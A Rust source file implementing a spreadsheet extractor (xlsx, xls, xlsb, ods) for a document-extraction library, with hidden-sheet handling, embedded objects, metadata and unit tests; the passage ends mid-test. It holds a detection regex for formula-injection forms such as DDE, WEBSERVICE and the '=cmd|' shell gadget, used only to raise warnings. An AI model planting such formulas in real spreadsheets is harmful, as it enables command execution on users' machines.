//! Excel spreadsheet extractor.

use crate::Result;
use crate::cancellation::check_cancelled;
use crate::core::config::ExtractionConfig;
use crate::extraction::excel::{
    DeclaredTableHeaders, SpreadsheetOptions, is_xlsx_family_path, read_converted_spreadsheet_file,
    read_excel_bytes_with_options, read_excel_file_with_options, read_xlsx_family_file_with_options,
    read_xlsx_table_headers, utf16_file_parts_to_utf8, utf16_parts_to_utf8,
};
use crate::extractors::security::SecurityBudget;
use crate::plugins::{InternalDocumentExtractor, Plugin};
use crate::types::internal::InternalDocument;
use crate::types::internal_builder::InternalDocumentBuilder;
use crate::types::metadata_keys;
use crate::types::page::PageContent;
use crate::types::tables::Table;
use crate::types::{ExcelMetadata, ExcelSheet, Metadata, ProcessingWarning};
use ahash::AHashMap;
use async_trait::async_trait;
use std::borrow::Cow;
use std::path::Path;
use std::sync::Arc;

/// DDE and external-call formula patterns that should surface as warnings.
///
/// Calamine resolves most formulas to their cached result value, so the raw
/// `=DDE(...)` string rarely appears in `Data::String` cells. However, some
/// tools store the formula string directly (e.g. when no cached value
/// exists), and calamine emits it verbatim. The patterns below catch the
/// known injection-vector forms. Matching is case-insensitive and anchored
/// to the start of the cell value to avoid false positives on plain text.
///
/// Patterns:
/// - `=DDE(` — Dynamic Data Exchange
/// - `=WEBSERVICE(` — HTTP fetch from external URL
/// - `=HYPERLINK(` — clickable URL (not execution, but disclosure risk)
/// - `=cmd|` — classic CSV/OOXML RCE gadget via DDE with cmd shell
static DDE_PATTERN: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();

fn dde_pattern() -> &'static regex::Regex {
    DDE_PATTERN.get_or_init(|| regex::Regex::new(r"(?i)^=(DDE\(|WEBSERVICE\(|HYPERLINK\(|cmd\|)").unwrap())
}

/// Classify the formula kind from a matching cell value for the warning message.
fn classify_formula(cell: &str) -> &'static str {
    let upper = cell.to_ascii_uppercase();
    if upper.starts_with("=DDE(") {
        "DDE"
    } else if upper.starts_with("=WEBSERVICE(") {
        "WEBSERVICE"
    } else if upper.starts_with("=HYPERLINK(") {
        "HYPERLINK"
    } else {
        "ExternalCall"
    }
}

const DDE_WARNING_SOURCE: &str = "excel_dde_scan";

/// Add one warning per cell of a sheet's grid that holds a DDE or external-call formula string.
///
/// The scan runs where a grid is built, because a grid leaves out parts of the sheet and only
/// its builder knows where each grid cell sits. `position` turns a grid row and column into the
/// zero-based sheet row and column, which the warning names one-based as `R<row>C<col>`.
/// `warnings` gets at most 100 of these per workbook, so an adversarial document cannot flood it.
pub(crate) fn warn_external_formulas(
    warnings: &mut Vec<ProcessingWarning>,
    sheet_name: &str,
    grid: &[Vec<String>],
    position: impl Fn(usize, usize) -> (u32, u32),
) {
    const MAX_DDE_WARNINGS: usize = 100;
    let pattern = dde_pattern();
    let mut count = warnings
        .iter()
        .filter(|warning| warning.source == DDE_WARNING_SOURCE)
        .count();

    for (row_idx, row) in grid.iter().enumerate() {
        for (col_idx, cell) in row.iter().enumerate() {
            if count >= MAX_DDE_WARNINGS {
                return;
            }
            if !cell.is_empty() && pattern.is_match(cell) {
                let kind = classify_formula(cell);
                let (sheet_row, sheet_col) = position(row_idx, col_idx);
                warnings.push(ProcessingWarning {
                    source: Cow::Borrowed(DDE_WARNING_SOURCE),
                    message: Cow::Owned(format!(
                        "Cell [{sheet_name}!R{row}C{col}] contains \
                         a {kind} formula that may reference external resources",
                        row = u64::from(sheet_row) + 1,
                        col = u64::from(sheet_col) + 1,
                    )),
                });
                count += 1;
            }
        }
    }
}

/// Remove the external-formula warnings added after the first `len` warnings, for a sheet
/// that was read and then left out of the output.
pub(crate) fn discard_external_formula_warnings(warnings: &mut Vec<ProcessingWarning>, len: usize) {
    let added = warnings.split_off(len);
    warnings.extend(added.into_iter().filter(|warning| warning.source != DDE_WARNING_SOURCE));
}

/// Validate an Excel workbook against security limits.
///
/// Iterates sheets and their cells, enforcing `max_table_cells` and
/// `max_content_size` via the provided [`SecurityBudget`].
fn validate_workbook_budget(workbook: &crate::types::ExcelWorkbook, budget: &mut SecurityBudget) -> crate::Result<()> {
    for sheet in &workbook.sheets {
        if let Some(ref cells) = sheet.table_cells {
            let row_count = cells.len();
            let col_count = cells.iter().map(|r| r.len()).max().unwrap_or(0);
            budget.add_cells(row_count.saturating_mul(col_count))?;
            for row in cells {
                for cell in row {
                    budget.account_text(cell.len())?;
                }
            }
        }
    }
    Ok(())
}

/// MIME types backed by an OOXML (or OOXML-derived binary) ZIP package, i.e.
/// formats that may carry embedded objects under `xl/embeddings/`
/// (xberg-io/xberg#78). `.xls`/`.xla` (legacy binary, not a ZIP) and `.ods`
/// (OpenDocument, different embedding convention) are excluded.
pub(crate) fn is_ooxml_zip_mime(mime_type: &str) -> bool {
    [
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        "application/vnd.ms-excel.sheet.macroEnabled.12",
        "application/vnd.ms-excel.addin.macroEnabled.12",
        "application/vnd.ms-excel.template.macroEnabled.12",
        "application/vnd.ms-excel.sheet.binary.macroEnabled.12",
        "application/vnd.openxmlformats-officedocument.spreadsheetml.template",
    ]
    .iter()
    .any(|known| known.eq_ignore_ascii_case(mime_type))
}

/// Whether the page's own text is read: the pages are consumed (`needs_page_tables`), or the output
/// format keeps the extractor's page text instead of re-rendering each page from its elements. With
/// Markdown, Djot, Html and DocTags output the pipeline replaces the page text of every page that
/// holds elements, so the sheet's markdown is dropped as soon as the grid has moved into the document.
fn needs_page_text(config: &ExtractionConfig) -> bool {
    use crate::core::config::OutputFormat;
    config.needs_page_tables()
        || !matches!(
            config.output_format,
            OutputFormat::Markdown | OutputFormat::Djot | OutputFormat::Html | OutputFormat::DocTags
        )
}

fn spreadsheet_options(config: &ExtractionConfig) -> SpreadsheetOptions {
    let filter = config.content_filter.as_ref();
    SpreadsheetOptions {
        final_view: config
            .spreadsheet_options
            .as_ref()
            .is_some_and(|options| options.final_view),
        skip_hidden_sheets: filter.is_some_and(|filter| !filter.include_hidden_text),
        skip_comments: filter.is_some_and(|filter| !filter.include_comments),
    }
}

#[cfg(feature = "office")]
fn is_binary_workbook_mime(mime_type: &str) -> bool {
    mime_type == "application/vnd.ms-excel.sheet.binary.macroEnabled.12"
}

/// The embedded objects to leave out with the hidden sheets, or `None` when they cannot be told
/// apart. `package` opens the workbook's ZIP package.
#[cfg(feature = "office")]
fn hidden_sheet_objects<R: std::io::Read + std::io::Seek>(
    workbook: &crate::types::ExcelWorkbook,
    binary_workbook: bool,
    options: SpreadsheetOptions,
    limit: usize,
    package: impl FnOnce() -> Option<R>,
) -> Option<std::collections::HashSet<String>> {
    // A binary workbook part names its sheets in a form the relationship walk cannot read, so
    // only the parser can say that such a workbook hides nothing. ~keep
    let binary_without_hidden_sheets = binary_workbook && !workbook.metadata.contains_key("hidden_sheets");
    if !options.skip_hidden_sheets || binary_without_hidden_sheets {
        return Some(Default::default());
    }
    crate::extraction::excel::hidden_sheet_embedding_parts(package()?, limit)
}

/// Extract the workbook's embedded objects into `doc`, leaving the `hidden` parts unread.
#[cfg(feature = "office")]
async fn attach_embedded_objects<R: std::io::Read + std::io::Seek + Send>(
    doc: &mut InternalDocument,
    package: R,
    hidden: Option<std::collections::HashSet<String>>,
    config: &ExtractionConfig,
) {
    use crate::extraction::ooxml_embedded::{extract_ooxml_embedded_objects_excluding, has_embedded_objects};

    let Some(hidden) = hidden else {
        if has_embedded_objects(package, "xl/embeddings/") {
            doc.processing_warnings.push(crate::types::ProcessingWarning {
                source: Cow::Borrowed("excel"),
                message: Cow::Borrowed(
                    "Could not tell which embedded objects belong to hidden sheets; no embedded objects \
                     were extracted",
                ),
            });
        }
        return;
    };
    let (children, warnings) =
        extract_ooxml_embedded_objects_excluding(package, "xl/embeddings/", "excel", config, &hidden).await;
    if !children.is_empty() {
        doc.children = Some(children);
    }
    doc.processing_warnings.extend(warnings);
}

/// `set_modified_date` is only built with `office`, which this extractor does not require.
fn record_modified_at(metadata: &mut Metadata, raw: Option<&str>) {
    let Some(raw) = raw.map(str::trim).filter(|raw| !raw.is_empty()) else {
        return;
    };
    match crate::utils::datetime::normalize_document_date(raw) {
        Some(date) => metadata.modified_at = Some(date),
        None => {
            metadata.additional.insert(
                Cow::Borrowed(crate::types::metadata_keys::SOURCE_MODIFIED_DATE),
                raw.into(),
            );
        }
    }
}

/// Excel spreadsheet extractor using calamine.
///
/// Supports: .xlsx, .xlsm, .xlam, .xltm, .xls, .xla, .xlsb, .ods
#[cfg_attr(alef, alef(skip))]
pub struct ExcelExtractor;

impl Default for ExcelExtractor {
    fn default() -> Self {
        Self::new()
    }
}

impl ExcelExtractor {
    pub(crate) fn new() -> Self {
        Self
    }

    /// Escape markdown-significant characters in a sheet name for use in a heading.
    ///
    /// Prevents adversarial or unusual sheet names from producing double headings (e.g.
    /// `## ## Profit`) or broken inline elements (e.g. `[Sales](evil)` rendered as a
    /// link). Escapes: `#`, `>`, `-`, `*`, `+`, `\`, `` ` ``, `_`, `[`, `]`, `<`, `>`.
    /// Leading whitespace is stripped because it is invisible and can confuse renderers.
    ///
    /// Scope: used only for the per-page heading in XLSX/ODS output; does not affect the
    /// stored `sheet_name` field, which always carries the raw name.
    fn escape_sheet_name_for_heading(name: &str) -> String {
        const INLINE_METACHARS: &[char] = &['\\', '`', '*', '_', '[', ']', '<', '>', '!'];

        let name = name.trim_start();
        let mut out = String::with_capacity(name.len() + 8);

        for (i, ch) in name.char_indices() {
            let needs_escape =
                (i == 0 && matches!(ch, '#' | '>' | '-' | '*' | '+' | '~')) || INLINE_METACHARS.contains(&ch);
            if needs_escape {
                out.push('\\');
            }
            out.push(ch);
        }

        out
    }

    /// Parse the `hidden_sheets` workbook-metadata entry (a comma-separated list of
    /// sheet names populated by `extraction::excel::extract_metadata` from calamine's
    /// `sheets_metadata()`) into the set of sheet names that are hidden or very-hidden
    /// (xberg-io/xberg#119). A sheet's own content carries no visibility flag, so this
    /// is the only way `build_internal_document` can tell a hidden sheet from a visible
    /// one.
    fn hidden_sheet_names(workbook: &crate::types::ExcelWorkbook) -> std::collections::HashSet<String> {
        workbook
            .metadata
            .get("hidden_sheets")
            .map(|names| names.split(", ").map(str::to_owned).collect())
            .unwrap_or_default()
    }

    /// Build an `InternalDocument` from the workbook.
    ///
    /// Each sheet becomes a table preceded by an H2 heading with the sheet name (when
    /// non-empty). A sheet hidden in the workbook (`hidden_sheets` metadata) has
    /// `" (hidden)"` appended to its heading so hidden content is distinguishable from
    /// visible content (xberg-io/xberg#119). Additionally, `prebuilt_pages` is set to
    /// `Some(Vec<PageContent>)` with one entry per sheet; the pipeline returns them as
    /// `ExtractedDocument.pages` only when `pages.extract_pages` is set.
    ///
    /// Empty sheets still produce a `PageContent` entry so the page index aligns with the
    /// sheet index. The top-level `content` remains the concatenation of all per-sheet
    /// content, preserving backward compat for callers that do not read `pages`.
    ///
    /// A sheet's first row is its table's header row only when an Excel table on the sheet
    /// declares a header row reading the same (`table_headers`).
    ///
    /// Each page carries its own copy of the sheet's table only with `page_tables`, which is off
    /// when nothing reads it (`needs_page_tables`); the grid then moves into the document.
    fn build_internal_document(
        workbook: crate::types::ExcelWorkbook,
        table_headers: &DeclaredTableHeaders,
        page_tables: bool,
        page_text: bool,
    ) -> InternalDocument {
        let mut builder = InternalDocumentBuilder::new("excel");
        let mut pages: Vec<PageContent> = Vec::with_capacity(workbook.sheets.len());
        let hidden_sheets = Self::hidden_sheet_names(&workbook);

        for (sheet_index, sheet) in workbook.sheets.into_iter().enumerate() {
            let page_number = (sheet_index + 1) as u32;
            let is_hidden = hidden_sheets.contains(sheet.name.as_str());
            let hidden_suffix = if is_hidden { " (hidden)" } else { "" };

            let ExcelSheet {
                name,
                markdown,
                table_cells,
                ..
            } = sheet;
            let name_opt = (!name.is_empty()).then(|| name.clone());

            if let Some(cells) = table_cells
                && !cells.is_empty()
            {
                if !name.is_empty() {
                    builder.push_heading(2, &format!("{name}{hidden_suffix}"), Some(page_number), None);
                }
                let columns = table_headers.declares(&name, &cells[0]).then(|| cells[0].clone());
                // The sheet's rendered markdown moves into the page; a named sheet prepends its
                // heading to that one buffer instead of formatting a second copy.
                let page_content = if !page_text {
                    drop(markdown);
                    String::new()
                } else if name.is_empty() {
                    markdown
                } else {
                    let mut content = markdown;
                    content.insert_str(
                        0,
                        &format!("## {}{hidden_suffix}\n\n", Self::escape_sheet_name_for_heading(&name)),
                    );
                    content
                };

                let tables = if page_tables {
                    vec![Arc::new(Table {
                        cells: cells.clone(),
                        page_number,
                        bounding_box: None,
                        columns: columns.clone(),
                        ..Default::default()
                    })]
                } else {
                    Vec::new()
                };
                builder.push_table_from_owned_cells_with_columns(cells, columns, Some(page_number), None);

                pages.push(PageContent {
                    page_number,
                    content: page_content,
                    tables,
                    image_indices: Vec::new(),
                    image_preprocessing: None,
                    hierarchy: None,
                    is_blank: Some(false),
                    layout_regions: None,
                    speaker_notes: None,
                    section_name: None,
                    sheet_name: name_opt,
                    ocr_confidence: None,
                    native_content: None,
                    geometry: None,
                    viewports: None,
                });
            } else {
                let content = match name_opt.as_deref() {
                    Some(n) => format!("## {}{hidden_suffix}\n\n", Self::escape_sheet_name_for_heading(n)),
                    None => String::new(),
                };

                pages.push(PageContent {
                    page_number,
                    content,
                    tables: Vec::new(),
                    image_indices: Vec::new(),
                    image_preprocessing: None,
                    hierarchy: None,
                    is_blank: Some(true),
                    layout_regions: None,
                    speaker_notes: None,
                    section_name: None,
                    sheet_name: name_opt,
                    ocr_confidence: None,
                    native_content: None,
                    geometry: None,
                    viewports: None,
                });
            }
        }

        let mut doc = builder.build();
        doc.prebuilt_pages = Some(pages);
        doc
    }
}

impl Plugin for ExcelExtractor {
    fn name(&self) -> &str {
        "excel-extractor"
    }

    fn version(&self) -> String {
        env!("CARGO_PKG_VERSION").to_string()
    }

    fn initialize(&self) -> Result<()> {
        Ok(())
    }

    fn shutdown(&self) -> Result<()> {
        Ok(())
    }
}

impl ExcelExtractor {
    /// Build an InternalDocument from a workbook with metadata.
    fn workbook_to_internal_document(
        workbook: crate::types::ExcelWorkbook,
        table_headers: &DeclaredTableHeaders,
        page_tables: bool,
        page_text: bool,
    ) -> InternalDocument {
        let sheet_names: Vec<String> = workbook.sheets.iter().map(|s| s.name.clone()).collect();
        let sheet_count = workbook.sheets.len() as u32;
        let excel_metadata = ExcelMetadata {
            sheet_count: Some(sheet_count),
            sheet_names: Some(sheet_names),
        };

        let mut additional = AHashMap::new();
        let wb_meta = &workbook.metadata;

        let title = wb_meta.get(metadata_keys::TITLE).cloned();
        let subject = wb_meta.get(metadata_keys::SUBJECT).cloned();
        let created_by = wb_meta
            .get(metadata_keys::CREATED_BY)
            .or_else(|| wb_meta.get("creator"))
            .cloned();
        let modified_by = wb_meta.get(metadata_keys::MODIFIED_BY).cloned();
        let created_at = wb_meta.get(metadata_keys::CREATED_AT).cloned();
        let modified_at = wb_meta.get(metadata_keys::MODIFIED_AT).cloned();
        let authors = created_by.as_ref().map(|a| vec![a.clone()]);
        let keywords = wb_meta.get(metadata_keys::KEYWORDS).map(|k| {
            k.split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect()
        });
        let language = wb_meta.get(metadata_keys::LANGUAGE).cloned();

        for (key, value) in &workbook.metadata {
            match key.as_str() {
                metadata_keys::TITLE
                | metadata_keys::SUBJECT
                | metadata_keys::CREATED_BY
                | "creator"
                | metadata_keys::MODIFIED_BY
                | metadata_keys::CREATED_AT
                | metadata_keys::MODIFIED_AT
                | metadata_keys::KEYWORDS
                | metadata_keys::LANGUAGE => {}
                key if crate::types::metadata_keys::is_reserved_metadata_key(key) => {}
                _ => {
                    additional.insert(Cow::Owned(key.clone()), serde_json::json!(value));
                }
            }
        }

        let mut metadata = Metadata {
            title,
            subject,
            authors,
            keywords,
            language,
            created_by,
            modified_by,
            format: Some(crate::types::FormatMetadata::Excel(excel_metadata)),
            additional,
            ..Default::default()
        };
        metadata.record_created_at(created_at.as_deref());
        record_modified_at(&mut metadata, modified_at.as_deref());

        let revisions = workbook.revisions.clone();

        let mut doc = Self::build_internal_document(workbook, table_headers, page_tables, page_text);
        doc.metadata = metadata;
        doc.revisions = revisions;

        doc
    }
}

#[cfg(all(feature = "tokio-runtime", not(target_arch = "wasm32")))]
pub(crate) async fn run_excel_read<T: Send + 'static>(
    runtime: &tokio::runtime::Handle,
    cancel: Option<&crate::cancellation::CancellationToken>,
    read: impl FnOnce() -> Result<T> + Send + 'static,
) -> Result<T> {
    use std::panic::{AssertUnwindSafe, catch_unwind};

    let batch = crate::core::batch_mode::is_batch_mode();
    crate::core::runtime::run_blocking(runtime, cancel, move |token| {
        let _sheet_cancel = crate::extraction::excel::scope_sheet_cancel(token);
        if batch {
            // Keep a parser panic confined to its workbook's batch item. ~keep
            catch_unwind(AssertUnwindSafe(read))
                .map_err(|_| crate::XbergError::parsing("Excel extraction task failed: worker panicked"))?
        } else {
            read()
        }
    })
    .await
}

impl ExcelExtractor {
    /// Shared body of `extract_content` and `extract_shared`: `owned` is the caller's buffer when it
    /// already has one, which a blocking task takes by handle instead of a copy.
    #[cfg_attr(feature = "otel", tracing::instrument(
        skip(self, content, owned, config),
        fields(
            { crate::telemetry::conventions::EXTRACTOR_NAME } = self.name(),
            { crate::telemetry::conventions::DOCUMENT_SIZE_BYTES } = content.len(),
        )
    ))]
    #[cfg_attr(any(not(feature = "tokio-runtime"), target_arch = "wasm32"), allow(unused_variables))]
    async fn extract_with_owner(
        &self,
        content: &[u8],
        owned: Option<bytes::Bytes>,
        mime_type: &str,
        config: &ExtractionConfig,
    ) -> Result<InternalDocument> {
        let extension = match mime_type {
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet" => ".xlsx",
            "application/vnd.ms-excel.sheet.macroEnabled.12" => ".xlsm",
            "application/vnd.ms-excel.addin.macroEnabled.12" => ".xlam",
            "application/vnd.ms-excel.template.macroEnabled.12" => ".xltm",
            "application/vnd.ms-excel" => ".xls",
            "application/vnd.ms-excel.addin.macroEnabled" => ".xla",
            "application/vnd.ms-excel.sheet.binary.macroEnabled.12" => ".xlsb",
            "application/vnd.oasis.opendocument.spreadsheet" => ".ods",
            _ => ".xlsx",
        };

        let security_limits = config.security_limits.clone().unwrap_or_default();
        let options = spreadsheet_options(config);

        let ooxml = is_ooxml_zip_mime(mime_type);
        #[cfg(feature = "office")]
        let (embeds, binary_workbook) = (
            ooxml && config.max_archive_depth > 0,
            is_binary_workbook_mime(mime_type),
        );
        let cancel = config.runtime.cancel_token.as_ref();
        check_cancelled(cancel)?;
        let read = move |content: &[u8]| {
            let converted = utf16_parts_to_utf8(content, &security_limits)?;
            let content = converted.as_deref().unwrap_or(content);
            let result = read_excel_bytes_with_options(content, extension, &security_limits, options)?;
            let table_headers = if ooxml {
                read_xlsx_table_headers(std::io::Cursor::new(content), security_limits.max_archive_size)
            } else {
                DeclaredTableHeaders::default()
            };
            #[cfg(feature = "office")]
            let hidden_objects = embeds
                .then(|| {
                    let limit = security_limits.max_archive_size;
                    hidden_sheet_objects(&result.0, binary_workbook, options, limit, || {
                        Some(std::io::Cursor::new(content))
                    })
                })
                .flatten();
            #[cfg(not(feature = "office"))]
            let hidden_objects = None::<std::collections::HashSet<String>>;
            Ok::<_, crate::XbergError>((result, table_headers, hidden_objects))
        };
        let ((workbook, read_warnings), table_headers, hidden_objects) = {
            #[cfg(all(feature = "tokio-runtime", not(target_arch = "wasm32")))]
            if let Some(runtime) = crate::core::runtime::current_global_runtime() {
                let content = crate::core::io::owned_or_copy(owned, content);
                run_excel_read(&runtime, cancel, move || read(&content)).await?
            } else {
                read(content)?
            }

            #[cfg(any(not(feature = "tokio-runtime"), target_arch = "wasm32"))]
            read(content)?
        };

        let mut budget = SecurityBudget::from_config(config);
        validate_workbook_budget(&workbook, &mut budget)?;
        let mut doc = Self::workbook_to_internal_document(
            workbook,
            &table_headers,
            config.needs_page_tables(),
            needs_page_text(config),
        );
        doc.processing_warnings.extend(read_warnings);
        doc.mime_type = mime_type.to_string();

        #[cfg(feature = "office")]
        if config.max_archive_depth > 0 && is_ooxml_zip_mime(mime_type) {
            attach_embedded_objects(&mut doc, std::io::Cursor::new(content), hidden_objects, config).await;
        }
        #[cfg(not(feature = "office"))]
        drop(hidden_objects);

        Ok(doc)
    }
}

#[cfg_attr(not(target_arch = "wasm32"), async_trait)]
#[cfg_attr(target_arch = "wasm32", async_trait(?Send))]
impl InternalDocumentExtractor for ExcelExtractor {
    async fn extract_content(
        &self,
        content: &[u8],
        mime_type: &str,
        config: &ExtractionConfig,
    ) -> Result<InternalDocument> {
        self.extract_with_owner(content, None, mime_type, config).await
    }

    async fn extract_shared(
        &self,
        content: bytes::Bytes,
        mime_type: &str,
        config: &ExtractionConfig,
    ) -> Result<InternalDocument> {
        self.extract_with_owner(&content, Some(content.clone()), mime_type, config)
            .await
    }

    #[cfg_attr(feature = "otel", tracing::instrument(
        skip(self, path, config),
        fields(
            { crate::telemetry::conventions::EXTRACTOR_NAME } = self.name(),
        )
    ))]
    async fn extract_path(&self, path: &Path, mime_type: &str, config: &ExtractionConfig) -> Result<InternalDocument> {
        let path_str = path
            .to_str()
            .ok_or_else(|| crate::XbergError::validation("Invalid file path".to_string()))?;

        use std::fs::File;
        use std::io::BufReader;

        let security_limits = config.security_limits.clone().unwrap_or_default();
        let ooxml = is_ooxml_zip_mime(mime_type);
        #[cfg(feature = "office")]
        let (embeds, binary_workbook) = (
            ooxml && config.max_archive_depth > 0,
            is_binary_workbook_mime(mime_type),
        );
        let options = spreadsheet_options(config);
        let cancel = config.runtime.cancel_token.as_ref();
        check_cancelled(cancel)?;
        let path_str = path_str.to_owned();
        let read = move || {
            let mut reader = if is_xlsx_family_path(&path_str) {
                Some(BufReader::new(File::open(&path_str)?))
            } else {
                None
            };
            let converted = utf16_file_parts_to_utf8(BufReader::new(File::open(&path_str)?), &security_limits)?;
            if let Some(data) = converted {
                let result = read_converted_spreadsheet_file(&path_str, &data, &security_limits, options)?;
                #[cfg(feature = "office")]
                let hidden_objects = embeds
                    .then(|| {
                        let limit = security_limits.max_archive_size;
                        hidden_sheet_objects(&result.0, binary_workbook, options, limit, || {
                            Some(std::io::Cursor::new(data.as_slice()))
                        })
                    })
                    .flatten();
                #[cfg(not(feature = "office"))]
                let hidden_objects = None::<std::collections::HashSet<String>>;
                let table_headers = if ooxml {
                    read_xlsx_table_headers(std::io::Cursor::new(data), security_limits.max_archive_size)
                } else {
                    DeclaredTableHeaders::default()
                };
                return Ok::<_, crate::XbergError>((result, table_headers, reader, hidden_objects));
            }
            let result = match &mut reader {
                Some(reader) => read_xlsx_family_file_with_options(reader, &security_limits, options)?,
                None => read_excel_file_with_options(&path_str, &security_limits, options)?,
            };
            #[cfg(feature = "office")]
            let hidden_objects = embeds
                .then(|| {
                    let limit = security_limits.max_archive_size;
                    hidden_sheet_objects(&result.0, binary_workbook, options, limit, || {
                        File::open(&path_str).ok().map(BufReader::new)
                    })
                })
                .flatten();
            #[cfg(not(feature = "office"))]
            let hidden_objects = None::<std::collections::HashSet<String>>;
            // Best effort: a package whose tables cannot be read declares no header rows.
            let table_headers = match (ooxml, &mut reader) {
                (false, _) => None,
                (true, Some(reader)) => {
                    use std::io::Seek;
                    reader
                        .rewind()
                        .ok()
                        .map(|()| read_xlsx_table_headers(&mut *reader, security_limits.max_archive_size))
                }
                (true, None) => File::open(&path_str)
                    .ok()
                    .map(|file| read_xlsx_table_headers(BufReader::new(file), security_limits.max_archive_size)),
            };
            Ok::<_, crate::XbergError>((result, table_headers.unwrap_or_default(), reader, hidden_objects))
        };
        let ((workbook, read_warnings), table_headers, reader, hidden_objects) = {
            #[cfg(all(feature = "tokio-runtime", not(target_arch = "wasm32")))]
            if let Some(runtime) = crate::core::runtime::current_global_runtime() {
                run_excel_read(&runtime, cancel, read).await?
            } else {
                read()?
            }

            #[cfg(any(not(feature = "tokio-runtime"), target_arch = "wasm32"))]
            read()?
        };
        #[cfg(not(feature = "office"))]
        drop((reader, hidden_objects));
        let mut budget = SecurityBudget::from_config(config);
        validate_workbook_budget(&workbook, &mut budget)?;
        let mut doc = Self::workbook_to_internal_document(
            workbook,
            &table_headers,
            config.needs_page_tables(),
            needs_page_text(config),
        );
        doc.processing_warnings.extend(read_warnings);
        doc.mime_type = mime_type.to_string();

        #[cfg(feature = "office")]
        if config.max_archive_depth > 0 && is_ooxml_zip_mime(mime_type) {
            use std::io::{Seek, SeekFrom};

            if let Some(mut reader) = reader {
                reader.seek(SeekFrom::Start(0))?;
                attach_embedded_objects(&mut doc, reader, hidden_objects, config).await;
            } else {
                let file_bytes = crate::core::io::open_file_bytes(path)?;
                let package = std::io::Cursor::new(&file_bytes[..]);
                attach_embedded_objects(&mut doc, package, hidden_objects, config).await;
            }
        }

        Ok(doc)
    }

    // A sheet over the limit is skipped with a warning while the workbook is read.
    fn enforces_table_cell_limit(&self) -> bool {
        false
    }

    fn supported_mime_types(&self) -> &[&str] {
        &[
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            "application/vnd.ms-excel.sheet.macroEnabled.12",
            "application/vnd.ms-excel.addin.macroEnabled.12",
            "application/vnd.ms-excel.template.macroEnabled.12",
            "application/vnd.ms-excel",
            "application/vnd.ms-excel.addin.macroEnabled",
            "application/vnd.ms-excel.sheet.binary.macroEnabled.12",
            "application/vnd.oasis.opendocument.spreadsheet",
            "application/vnd.openxmlformats-officedocument.spreadsheetml.template",
        ]
    }

    fn priority(&self) -> i32 {
        50
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::extraction::excel::read_excel_bytes;
    use crate::types::{ExcelSheet, ExcelWorkbook};
    use std::collections::HashMap;

    fn make_sheet(name: &str, cells: Option<Vec<Vec<String>>>) -> ExcelSheet {
        let (markdown, row_count, col_count, cell_count) = match cells.as_ref() {
            Some(c) if !c.is_empty() => {
                let rows = c.len();
                let cols = c.iter().map(|r| r.len()).max().unwrap_or(0);
                let count = c.iter().flat_map(|r| r.iter()).filter(|s| !s.is_empty()).count();
                let mut md = String::new();
                for (i, row) in c.iter().enumerate() {
                    md.push('|');
                    for cell in row {
                        md.push(' ');
                        md.push_str(cell);
                        md.push_str(" |");
                    }
                    md.push('\n');
                    if i == 0 && c.len() > 1 {
                        md.push('|');
                        for _ in row {
                            md.push_str(" --- |");
                        }
                        md.push('\n');
                    }
                }
                (md, rows, cols, count)
            }
            _ => (String::new(), 0, 0, 0),
        };
        ExcelSheet {
            name: name.to_string(),
            markdown,
            row_count,
            col_count,
            cell_count,
            table_cells: cells,
        }
    }

    fn make_workbook(sheets: Vec<ExcelSheet>) -> ExcelWorkbook {
        ExcelWorkbook {
            sheets,
            metadata: HashMap::new(),
            revisions: None,
        }
    }

    #[test]
    fn should_not_copy_a_reserved_workbook_property() {
        let mut workbook = make_workbook(vec![]);
        for key in ["extraction_method", "xberg:internal:x", "slug"] {
            workbook.metadata.insert(key.to_string(), "value".to_string());
        }

        let doc = ExcelExtractor::workbook_to_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let keys: Vec<&str> = doc.metadata.additional.keys().map(|key| key.as_ref()).collect();
        assert_eq!(keys, ["slug"]);
    }

    #[test]
    fn test_excel_extractor_plugin_interface() {
        let extractor = ExcelExtractor::new();
        assert_eq!(extractor.name(), "excel-extractor");
        assert!(extractor.initialize().is_ok());
        assert!(extractor.shutdown().is_ok());
    }

    #[test]
    fn test_excel_extractor_supported_mime_types() {
        let extractor = ExcelExtractor::new();
        let mime_types = extractor.supported_mime_types();
        assert_eq!(mime_types.len(), 9);
        assert!(mime_types.contains(&"application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"));
        assert!(mime_types.contains(&"application/vnd.ms-excel"));
    }

    #[test]
    fn test_prebuilt_pages_always_some() {
        let workbook = make_workbook(vec![]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);
        assert!(doc.prebuilt_pages.is_some());
        assert_eq!(doc.prebuilt_pages.unwrap().len(), 0);
    }

    #[test]
    fn test_single_sheet_produces_one_page() {
        let cells = vec![
            vec!["Name".to_string(), "Value".to_string()],
            vec!["A".to_string(), "1".to_string()],
        ];
        let workbook = make_workbook(vec![make_sheet("Sheet1", Some(cells))]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 1);
        assert_eq!(pages[0].page_number, 1);
        assert_eq!(pages[0].sheet_name.as_deref(), Some("Sheet1"));
        assert_eq!(pages[0].section_name, None);
        assert!(pages[0].content.contains("Sheet1"));
        assert_eq!(pages[0].tables.len(), 1);
        assert_eq!(pages[0].is_blank, Some(false));
    }

    #[test]
    fn a_sheet_page_and_the_document_list_share_one_table_allocation() {
        let cells = vec![vec!["Name".to_string()], vec!["A".to_string()]];
        let workbook = make_workbook(vec![make_sheet("Sheet1", Some(cells.clone()))]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);
        let result =
            crate::extraction::derive::derive_extraction_result(doc, false, crate::core::config::OutputFormat::Plain);
        let pages = result.pages.expect("pages");
        assert!(
            Arc::ptr_eq(&pages[0].tables[0], &result.tables[0]),
            "the page and the document share one grid"
        );
        assert_eq!(result.tables[0].cells, cells);
    }

    #[test]
    fn a_plain_sheet_page_starts_with_its_sheet_name() {
        let cells = |value: &str| Some(vec![vec!["Item".to_string(), value.to_string()]]);
        let workbook = make_workbook(vec![
            make_sheet("Budget", cells("10")),
            make_sheet("Notes", cells("20")),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);
        let result =
